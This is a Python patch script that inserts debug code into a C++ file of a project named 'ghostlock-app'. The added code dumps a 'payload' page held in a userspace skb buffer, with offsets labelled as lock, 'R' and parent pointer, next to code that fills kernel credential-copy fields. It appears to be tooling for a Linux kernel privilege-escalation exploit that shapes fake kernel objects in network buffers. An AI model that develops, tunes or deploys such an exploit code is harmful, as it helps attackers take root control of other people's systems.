p = r"ghostlock-app\src\core\support\util.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

old = nl.join([
    "            if (write_layout.needs_credential_copy &&",
    "                !fill_profile_cred_copy(p, tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF)) {",
    "                return 0;",
    "            }",
    "        }",
    "        return 1;",
    "    }",
])
assert old in s, "tail not found"

new = nl.join([
    "            if (write_layout.needs_credential_copy &&",
    "                !fill_profile_cred_copy(p, tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF)) {",
    "                return 0;",
    "            }",
    "        }",
    "        /* The payload is the userspace skb buffer, so its bytes can be read",
    "         * back directly: this prints the windows the clean shape relies on",
    "         * (lock at +0xE00, R at +0xE80, parent at +0xF00) and proves whether",
    "         * a later build step overwrote them. */",
    "        const auto rd = [p](size_t off) {",
    "            uint64_t v = 0;",
    "            __builtin_memcpy(&v, p + off, sizeof v);",
    "            return v;",
    "        };",
    "        pr_info(\"page e00=%016llx e08=%016llx e10=%016llx e18=%016llx \"",
    "                \"e80=%016llx e88=%016llx f00=%016llx f10=%016llx\\n\",",
    "                (unsigned long long) rd(0xE00), (unsigned long long) rd(0xE08),",
    "                (unsigned long long) rd(0xE10), (unsigned long long) rd(0xE18),",
    "                (unsigned long long) rd(0xE80), (unsigned long long) rd(0xE88),",
    "                (unsigned long long) rd(0xF00), (unsigned long long) rd(0xF10));",
    "        return 1;",
    "    }",
])
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("payload page dump added")
